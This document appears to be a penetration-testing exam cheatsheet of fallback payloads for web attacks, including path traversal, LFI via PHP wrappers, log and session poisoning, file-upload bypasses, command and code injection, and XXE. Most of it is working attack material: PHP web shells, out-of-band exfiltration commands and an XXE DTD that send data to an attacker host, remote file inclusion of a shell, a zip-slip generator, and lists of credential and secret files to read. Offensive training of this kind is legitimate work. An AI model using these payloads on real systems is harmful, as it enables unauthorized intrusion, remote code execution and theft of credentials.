# 📜 Phase 4 Cheatsheet: Fallbacks and Variants

**Primary playbook:** [🧭 phase-walkthrough.md](<./🧭 phase-walkthrough.md>). Use this file when a walkthrough payload fails, the content-type or OS differs, or you need a longer per-technique list, a manual fallback, or a flag reference. Section names match the walkthrough's **If it fails** lines. Worked, line-by-line solutions for each technique are in [🧪 LABS/FileAttacks.md](<./🧪 LABS/FileAttacks.md>).

Placeholders follow the walkthrough: `<URL>`, `<PARAM>`, `<FILE>`, `<N>`, `<OS>`, `<WEBROOT>`, `<CMD>`, `<ATTACKER>`, `<REQ_FILE>`, `<SCHEME>`, `<VHOST>`, `<COOKIE>`, `<PROXY>`. Kali has no internet, so ffuf/commix's own wordlists and tamper options are what you have — nothing here needs an external payload repository, and any out-of-band listener must be a same-subnet host, never a public service.

⚠️ marks a tool I could not confirm as preinstalled on your exam image. Test it once in the drill; if missing, use the curl/Burp fallback next to it, never install.

---

## Table of contents

- [Detection probe variants](#detection-probe-variants)
- [Path traversal payload bank](#path-traversal-payload-bank)
- [Sensitive file path reference](#sensitive-file-path-reference)
- [PHP wrapper reference](#php-wrapper-reference)
- [Log and session poisoning cookbook](#log-and-session-poisoning-cookbook)
- [File upload bypass bank](#file-upload-bypass-bank)
- [OS command injection payload bank](#os-command-injection-payload-bank)
- [Code injection payload bank](#code-injection-payload-bank)
- [XXE payload bank](#xxe-payload-bank)
  - [Classic and SSRF variants](#classic-and-ssrf-variants)
  - [Blind / out-of-band variants](#blind--out-of-band-variants)
  - [Non-raw-XML carriers](#non-raw-xml-carriers)
  - [Denial-of-service caution](#denial-of-service-caution)
- [Backup and unreferenced file wordlist](#backup-and-unreferenced-file-wordlist)
- [ffuf and commix flag reference](#ffuf-and-commix-flag-reference)
- [Tool fallbacks](#tool-fallbacks)
- [Reading output](#reading-output)

---

## Detection probe variants

```bash
# Query-string path parameter
curl -sk -o /tmp/t.html "<SCHEME>://<VHOST>/<URL>?<PARAM>=../../../etc/passwd"
curl -sk -o /tmp/b.html "<SCHEME>://<VHOST>/<URL>?<PARAM>=legit.txt"
diff /tmp/b.html /tmp/t.html

# POST body, form-encoded
curl -sk --data-urlencode "<PARAM>=../../../etc/passwd" "<SCHEME>://<VHOST>/<URL>"

# JSON body (jq keeps the quoting correct)
echo '{"<PARAM>":"legit.txt"}' | jq '.["<PARAM>"]="../../../etc/passwd"' | curl -sk -X POST "<SCHEME>://<VHOST>/<URL>" -H "Content-Type: application/json" -d @- -o /tmp/t.html

# Multipart upload — filename field itself as the traversal vector
curl -sk -F "file=@/etc/hostname;filename=../../../../var/www/html/shell.php" "<SCHEME>://<VHOST>/<URL>"

# Headers and cookies, one at a time (command injection candidates too)
for h in "User-Agent" "Referer" "X-Forwarded-For"; do curl -sk "<SCHEME>://<VHOST>/<URL>" -H "$h: ; id" -o /tmp/t.html -w "%{size_download}\n"; done
curl -sk "<SCHEME>://<VHOST>/<URL>" -b "<COOKIE>; file=../../../etc/passwd"

# XML body
curl -sk -X POST "<SCHEME>://<VHOST>/<URL>" -H "Content-Type: application/xml" --data '<?xml version="1.0"?><!DOCTYPE r [ <!ENTITY x SYSTEM "file:///etc/passwd"> ]><r>&x;</r>'

# Bulk sweep over a saved parameter list (one per line, from Phase 1 block J)
while read p; do
  s1=$(curl -sk -o /dev/null -w "%{size_download}" -G "<SCHEME>://<VHOST>/<URL>" --data-urlencode "$p=legit.txt")
  s2=$(curl -sk -o /dev/null -w "%{size_download}" -G "<SCHEME>://<VHOST>/<URL>" --data-urlencode "$p=../../../etc/passwd")
  [ "$s1" != "$s2" ] && echo "$p: $s1 vs $s2 — candidate"
done < recon/params.txt
```

---

## Path traversal payload bank

```text
../../../etc/passwd
../../../../../../etc/passwd
../../../../../../../../etc/passwd
..\..\..\windows\win.ini
..\..\..\..\..\..\windows\win.ini
```

**Encoding and filter-bypass variants, try in this order when the plain sequence is stripped or blocked:**

```text
%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd              URL-encoded
%2e%2e/%2e%2e/%2e%2e/etc/passwd                        partially encoded
%252e%252e%252f%252e%252e%252f%252e%252e%252fetc%252fpasswd   double URL-encoded (bypasses a single decode pass)
....//....//....//etc/passwd                           non-recursive strip bypass (../ survives after one strip)
..\/..\/..\/etc/passwd                                 mixed separator
..%c0%af..%c0%afetc%c0%afpasswd                        overlong UTF-8 encoding (older IIS/Tomcat)
/etc/passwd%00.jpg                                     null byte, legacy PHP < 5.3.4 only
/var/www/html/../../../etc/passwd                      prefix/"starts with base path" bypass
....\/....\/....\/windows\win.ini                      Windows non-recursive variant
```

**Absolute path, when traversal depth is unknown or the app already roots at a known base:**

```text
/etc/passwd
C:\Windows\win.ini
file:///etc/passwd        (when the sink accepts a URI, not just a bare path)
```

⚠️ **dotdotpwn** automates sweeping every variant above against a known injection point: `dotdotpwn -m http -h <VHOST> -O <PATH> -x <PORT> -k "root:"`. Confirm one variant manually first — a tool hit without manual confirmation is still worth re-verifying before reporting.

---

## Sensitive file path reference

| OS / stack | Path | Why it matters |
|---|---|---|
| Linux | `/etc/passwd` | Universal confirmation, no privilege needed |
| Linux | `/etc/shadow` | Needs root-owned process; a miss does not disprove traversal |
| Linux | `/etc/hosts`, `/etc/hostname` | Quick confirmation, often used inside SVG/XXE PoCs |
| Linux | `/proc/self/environ` | Can carry an injected `User-Agent` for LFI-to-RCE |
| Linux | `/proc/self/cmdline`, `/proc/self/maps` | Process/binary path disclosure |
| Linux | `/var/log/apache2/access.log`, `/var/log/apache2/error.log` | Apache log poisoning target |
| Linux | `/var/log/nginx/access.log` | Nginx log poisoning target |
| Linux | `/var/log/auth.log`, `/var/log/secure` | SSH log poisoning target (inject via a failed login's username) |
| Linux | `/var/log/vsftpd.log` | FTP log poisoning target |
| Linux | `/var/mail/<user>`, `/var/spool/mail/<user>` | Mail log poisoning target |
| Linux | `~/.ssh/id_rsa`, `~/.bash_history` | Credentials and operator history |
| Linux | App's `.env`, `config.php`, `wp-config.php`, `settings.py` | Application secrets |
| Windows | `C:\Windows\win.ini` | Universal confirmation |
| Windows | `C:\Windows\System32\drivers\etc\hosts` | Confirms OS and traversal depth |
| Windows | `C:\inetpub\wwwroot\web.config` | IIS configuration, often has credentials |
| Windows | `C:\inetpub\logs\LogFiles\W3SVC1\*.log` | IIS log poisoning target |
| Windows | `C:\xampp\apache\logs\access.log` | XAMPP/Apache-on-Windows log poisoning target |
| Windows | `C:\Windows\Panther\Unattend.xml` | Leftover deployment credentials, legacy installs |

---

## PHP wrapper reference

| Wrapper | Use | Requirement |
|---|---|---|
| `php://filter/convert.base64-encode/resource=<FILE>` | Read a file's source, base64-encoded | None — works with default settings |
| `php://filter/convert.base64-decode/resource=<FILE>` | Occasionally needed when a filter chain expects decoded input | None |
| `php://filter/string.rot13/resource=<FILE>` | Alternate obfuscation, rarely needed | None |
| `php://filter/zlib.deflate\|convert.base64-encode/resource=<FILE>` | Chained filters, useful against size-based output filtering | None |
| `php://input` | POST body becomes the included/executed code | `allow_url_include=On` |
| `data://text/plain;base64,<BASE64_PHP_PAYLOAD>` | Inline base64-encoded code execution | `allow_url_include=On` |
| `data://text/plain,<?php system($_GET['cmd']);?>` | Inline plaintext code execution (must avoid characters the URL rejects) | `allow_url_include=On` |
| `expect://<CMD>` | Direct command execution | `expect` PECL extension (rare) |
| `zip://<PATH_TO_ZIP>#<INTERNAL_FILE>` | Execute a file from inside an uploaded zip archive | A zip upload channel |
| `phar://<PATH_TO_PHAR_OR_ZIP>/<INTERNAL_FILE>` | Execute a file from inside a phar/zip; can also trigger PHP object injection via `__wakeup`/`__destruct` | A phar/zip-capable upload channel |
| `glob://<PATTERN>` | Directory listing via a glob pattern | None |
| `compress.zlib://<FILE>` | Read a gzip-compressed file transparently | None |
| `http://<ATTACKER>/shell.txt` | Classic RFI, fetch and execute a remote payload | `allow_url_include=On` AND `allow_url_fopen=On` |

**Reading wrapper output:**

```bash
curl -sk "<SCHEME>://<VHOST>/<URL>?<PARAM>=php://filter/convert.base64-encode/resource=<FILE>" | grep -oP '(?<=>)[A-Za-z0-9+/=]+(?=<)' | base64 -d
```

---

## Log and session poisoning cookbook

**Apache/Nginx access log:**

```text
1. Send a request with: User-Agent: <?php system($_GET['cmd']); ?>
2. Include the log through the confirmed LFI:
   <PARAM>=../../../../../../var/log/apache2/access.log&cmd=id
   <PARAM>=../../../../../../var/log/nginx/access.log&cmd=id
```

**SSH auth log (needs a reachable SSH service, same target or pivot):**

```bash
ssh '<?php system($_GET["cmd"]); ?>'@<VHOST>   # username becomes the injected payload, login will fail — that's expected
```

```text
<PARAM>=../../../../../../var/log/auth.log&cmd=id
```

**FTP log (vsftpd), if FTP is reachable:**

```bash
ftp <VHOST>
# at the Name prompt:
USER <?php system($_GET["cmd"]); ?>
```

```text
<PARAM>=../../../../../../var/log/vsftpd.log&cmd=id
```

**PHP session file poisoning:**

```text
1. Set any session-stored value (search term, language preference, a comment) to: <?php system($_GET['cmd']); ?>
2. Note your own PHPSESSID from the session cookie.
3. Include the session file:
   <PARAM>=../../../../../../var/lib/php/sessions/sess_<PHPSESSID>&cmd=id    Debian/Ubuntu default
   <PARAM>=../../../../../../tmp/sess_<PHPSESSID>&cmd=id                     some distros/configs
```

**Mail log, if the app sends mail with attacker-controlled content:**

```text
<PARAM>=../../../../../../var/mail/www-data&cmd=id
```

---

## File upload bypass bank

**Content-Type / client-side bypass:**

```text
Content-Type: application/x-php  →  image/jpeg
Content-Type: application/x-php  →  image/png
```

**Extension bypass — alternate executable extensions (PHP example, adapt per stack):**

```text
shell.phtml
shell.php3
shell.php4
shell.php5
shell.phar
shell.pHp         (case variation, case-insensitive filesystems/filters)
shell.php.jpg     (double extension, relies on the server using the last dot incorrectly, or a misconfigured handler)
shell.jpg.php
```

**Legacy/edge-case bypasses:**

```text
shell.php%00.jpg          null byte truncation, PHP < 5.3.4
shell.php.                trailing dot, stripped by some filesystems after the extension check
shell.php%20              trailing space, same idea
shell.asp;.jpg            IIS semicolon trick — IIS executes up to the semicolon
shell.php::$DATA          NTFS alternate data stream trick (legacy IIS)
```

**Directory escape via the filename field:**

```text
Content-Disposition: form-data; name="file"; filename="../../../../var/www/html/shell.php"
```

**`.htaccess` extension override (Apache, `AllowOverride` must permit it):**

```apacheconf
AddType application/x-httpd-php .jpg
```

```apacheconf
# Alternate: force PHP execution of any uploaded file regardless of extension
<FilesMatch ".*">
    SetHandler application/x-httpd-php
</FilesMatch>
```

**Magic-byte / polyglot bypass, against content-sniffing filters:**

```text
GIF89a;<?php system($_GET['cmd']); ?>                              (GIF magic bytes + payload)
\xFF\xD8\xFF\xE0<?php system($_GET['cmd']); ?>                      (JPEG magic bytes + payload)
```

```bash
exiftool -Comment='<?php system($_GET["cmd"]); ?>' legit.jpg -o shell.jpg
```

**Race condition upload** (rare, worth knowing): upload the shell, then request it in a tight loop before the server's post-upload validation/deletion completes:

```bash
curl -sk -F "file=@shell.php" "<SCHEME>://<VHOST>/upload" & for i in $(seq 1 50); do curl -sk "<SCHEME>://<VHOST>/uploads/shell.php?cmd=id"; done
```

**Zip-slip, for archive-extracting uploads:** a crafted zip whose internal entry names contain `../` can write outside the intended extraction directory:

```bash
python3 -c "
import zipfile
z = zipfile.ZipFile('evil.zip', 'w')
z.writestr('../../../../var/www/html/shell.php', '<?php system(\$_GET[\"cmd\"]); ?>')
z.close()
"
```

---

## OS command injection payload bank

**Separators, Linux/POSIX shells:**

```text
; id
; id #
| id
|| id
& id
&& id
`id`
$(id)
%0a id                (newline, URL-encoded)
```

**Separators, Windows `cmd.exe`:**

```text
& id
&& id
| id
|| id
```
PowerShell adds `;` as a statement separator; `cmd.exe` does not support backticks or `$()` as execution syntax the way POSIX shells do.

**Blind timing confirmation:**

```text
; ping -c 10 127.0.0.1         Linux
& ping -n 10 127.0.0.1         Windows
; sleep 10                      Linux, if ping is filtered
powershell -c "Start-Sleep -s 10"   Windows, if ping is filtered
```

**Blind extraction, output redirection to a web-reachable path:**

```text
; whoami > /var/www/html/static/out.txt
; id > /var/www/static/out.txt 2>&1
```

**Blind extraction, out-of-band (same-subnet listener only, Kali has no internet):**

```text
; curl http://<ATTACKER>/$(whoami)
; wget http://<ATTACKER>/?x=$(whoami)
; nslookup $(whoami).<ATTACKER>
; ping -c 1 $(whoami).<ATTACKER>
```

**Filter-bypass variants, when separators or spaces are stripped:**

```text
${IFS}                used instead of a literal space: cat${IFS}/etc/passwd
{cat,/etc/passwd}      brace expansion avoids a space entirely
c''at /etc/pa''sswd    empty-quote splitting to break a keyword blacklist
w'h'oami               same idea, single-quote splitting
```

---

## Code injection payload bank

| Language / sink | Confirmation payload | Notes |
|---|---|---|
| PHP `eval()` | `;phpinfo();` or `' . phpinfo() . '` | Depends on how the value reaches `eval` (string context) |
| Python `eval()` | `__import__('os').system('id')` | Blind-safe, no direct output needed if redirected |
| Python `pickle.loads()` | A crafted pickle with `__reduce__` calling `os.system` | Needs a serialized-object sink, not a plain parameter |
| Node `vm`/`eval` | `require('child_process').execSync('id').toString()` | Confirm Node backend from Phase 1 first |
| Ruby `eval`/`instance_eval` | `` `id` `` or `system('id')` | Rare on this exam; confirm Ruby backend first |
| Java EL / OGNL (Struts-style) | `#{...}` / `%{...}` expression invoking `Runtime.exec` | Distinct from SSTI (Phase 8 scope) — only relevant if the sink is explicitly an expression evaluator, not a template |

A pure template-injection sink (`{{7*7}}` style) belongs to Phase 8's SSTI coverage, not this phase — note it as a lead and keep this block to genuine `eval`/deserialization-style sinks.

---

## XXE payload bank

### Classic and SSRF variants

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [ <!ENTITY xxe SYSTEM "file:///etc/passwd"> ]>
<data>&xxe;</data>
```

```xml
<!-- Windows target -->
<!DOCTYPE foo [ <!ENTITY xxe SYSTEM "file:///c:/windows/win.ini"> ]>
```

```xml
<!-- SSRF: internal network / cloud metadata probing -->
<!DOCTYPE foo [ <!ENTITY xxe SYSTEM "http://169.254.169.254/latest/meta-data/"> ]>
<!DOCTYPE foo [ <!ENTITY xxe SYSTEM "http://<INTERNAL_HOST>:<INTERNAL_PORT>/"> ]>
```

```xml
<!-- XInclude, when only a value inside existing XML is controlled -->
<foo xmlns:xi="http://www.w3.org/2001/XInclude">
  <xi:include parse="text" href="file:///etc/passwd"/>
</foo>
```

```xml
<!-- Error-based: force the parser to throw an error containing the file content -->
<!DOCTYPE foo [
  <!ENTITY % file SYSTEM "file:///etc/passwd">
  <!ENTITY % wrapper "<!ENTITY &#x25; error SYSTEM 'file:///nonexistent/%file;'>">
  %wrapper;
  %error;
]>
```

### Blind / out-of-band variants

```xml
<!-- evil.dtd, hosted on a listener reachable from the target -->
<!ENTITY % file SYSTEM "file:///etc/passwd">
<!ENTITY % eval "<!ENTITY &#x25; exfil SYSTEM 'http://<ATTACKER>/?x=%file;'>">
%eval;
%exfil;
```

```xml
<!DOCTYPE foo [ <!ENTITY % xxe SYSTEM "http://<ATTACKER>/evil.dtd"> %xxe; ]>
```

```xml
<!-- Pure OOB confirmation only, no exfiltration, when a listener's log is enough -->
<!DOCTYPE foo [ <!ENTITY % xxe SYSTEM "http://<ATTACKER>/confirm"> %xxe; ]>
```

Start a listener before sending either payload:

```bash
nc -lvnp 80
python3 -m http.server 80
```

### Non-raw-XML carriers

```xml
<!-- SVG upload, rendered as an image -->
<?xml version="1.0" standalone="yes"?>
<!DOCTYPE test [ <!ENTITY xxe SYSTEM "file:///etc/hostname" > ]>
<svg width="128px" height="128px" xmlns:xlink="http://www.w3.org/1999/xlink" xmlns="http://www.w3.org/2000/svg" version="1.1">
<text font-size="16" x="0" y="16">&xxe;</text>
</svg>
```

```bash
# DOCX/XLSX/PPTX are zip archives of XML parts — edit, then re-zip
unzip document.docx -d document_extracted
# inject the DOCTYPE/entity into document_extracted/word/document.xml, inside its <w:t> text run
cd document_extracted && zip -r ../evil.docx . && cd ..
```

```xml
<!-- SOAP body -->
<?xml version="1.0"?>
<soap:Envelope xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/">
<soap:Body>
<!DOCTYPE foo [ <!ENTITY xxe SYSTEM "file:///etc/passwd"> ]>
<lookup>&xxe;</lookup>
</soap:Body>
</soap:Envelope>
```

### Denial-of-service caution

The "billion laughs" exponential entity-expansion pattern is a documented XXE-adjacent DoS, not a data-extraction technique — do not fire it against a shared exam target; it is mentioned here only so the pattern is recognised if seen in a question, not reproduced:

```xml
<!DOCTYPE lolz [ <!ENTITY lol "lol"><!ENTITY lol2 "&lol;&lol;&lol;&lol;&lol;&lol;&lol;&lol;&lol;&lol;"> ]>
```

---

## Backup and unreferenced file wordlist

```text
.bak  .old  .orig  .backup  .save  .swp  .swo  .tmp  .copy  ~  .1  .zip  .tar.gz  .rar  .sql  .log
```

Combine each application filename with each suffix (`index.php.bak`, `config.php~`), and check these fixed, high-yield paths directly:

```text
.git/HEAD
.git/config
.svn/entries
.DS_Store
.env
.env.bak
config.php.bak
config.php.old
config.php~
wp-config.php.bak
wp-config.php~
web.config.bak
web.config.old
backup.zip
backup.sql
site-backup.tar.gz
```

```bash
for f in $(cat recon/files.txt); do
  for s in .bak .old .orig .zip .tar.gz .swp '~' .save .1; do
    curl -sk -o /dev/null -w "%{http_code} $f$s\n" "<SCHEME>://<VHOST>/$f$s"
  done
done | grep -v '^404'
```

---

## ffuf and commix flag reference

**ffuf, directory/backup/extension discovery:**

```bash
ffuf -u "<SCHEME>://<VHOST>/FUZZ" -w /usr/share/seclists/Discovery/Web-Content/raft-medium-directories.txt -mc 200,301,302,403 -t 40
ffuf -u "<SCHEME>://<VHOST>/<PATH>FUZZ" -w /usr/share/seclists/Discovery/Web-Content/raft-small-extensions.txt -mc 200
ffuf -u "<SCHEME>://<VHOST>/FUZZ" -w recon/backup-names.txt -mc 200 -fs <BASELINE_SIZE>   # -fs filters out a known soft-404 size
```

| Flag | Meaning |
|---|---|
| `-u` | Target URL, `FUZZ` marks the injection point |
| `-w` | Wordlist path |
| `-mc` | Match status codes |
| `-fs` / `-fc` / `-fw` | Filter by size / code / word count — calibrate against a baseline first |
| `-t` | Threads; keep moderate, do not run alongside a second fuzzer |
| `-recursion` | Recurse into discovered directories |
| `-x <PROXY>` | Route through Burp for evidence |

**commix, command injection:**

```bash
commix --url="<SCHEME>://<VHOST>/<URL>?<PARAM>=1" --batch
commix -r <REQ_FILE> -p "<PARAM>" --batch
commix -r <REQ_FILE> -p "<PARAM>" --batch --technique=classic
commix -r <REQ_FILE> -p "<PARAM>" --batch --technique=time-based --time-sec=5
commix -r <REQ_FILE> -p "<PARAM>" --batch -x "<PROXY>"
```

| Flag | Meaning |
|---|---|
| `--url` / `-r` | Direct URL, or a saved raw request file |
| `-p` | Pin the parameter already confirmed manually |
| `--batch` | Accept defaults, no interactive prompts |
| `--technique` | Restrict to `classic` (in-band), `time-based`, `eval-based`, `file-based` |
| `-x` | Route through Burp for evidence |
| `--os-cmd=<CMD>` | Run one specific command instead of the default enumeration |

---

## Tool fallbacks

| Primary | ⚠️ | Fallback |
|---|---|---|
| ffuf | Not preinstalled on every Kali image build | `gobuster dir -u <URL> -w <WORDLIST>` or a manual curl loop |
| commix | Usually present; confirm with `commix --version` | Manual separator probing per the walkthrough/cheatsheet bank |
| dotdotpwn | Rarely preinstalled | Manual traversal payload bank, above |
| exiftool | Usually present | `python3 -c` with the `Pillow`/raw-bytes approach to embed a payload in image metadata |
| nc / netcat | Present | `python3 -m http.server` for a simple OOB listener |

---

## Reading output

- **`php://filter` responses** are base64 inside the page's normal HTML — isolate the base64 block (`grep -oP` or copy from Burp's response) and `base64 -d` locally; do not expect it to render as readable PHP in the browser.
- **Log/session poisoning output** appears wherever the `include`'d file's executed PHP sends its output — usually the whole page, since the log/session file's surrounding content (other log lines, other session keys) is also echoed; isolate the `cmd` output visually or with `grep`.
- **Upload execution confirmation** is the actual command output (`uid=33(www-data)...`), not a `200` status alone — a stored-but-static file returns its own content type, not a shell prompt.
- **XXE in-band output** appears wherever the original entity's context rendered — read the file content directly from the response body, or from the specific error message if the read was error-based.
- **OOB XXE/command exfiltration** appears in the listener's own log (`nc`/`python3 -m http.server` output), not in the application's response — check the listener terminal, not just Burp.
- **ffuf/commix transcripts**: copy the full terminal output (not just a screenshot) to the host PC before a reset — the exact flags used are part of the evidence for a reproducible finding.
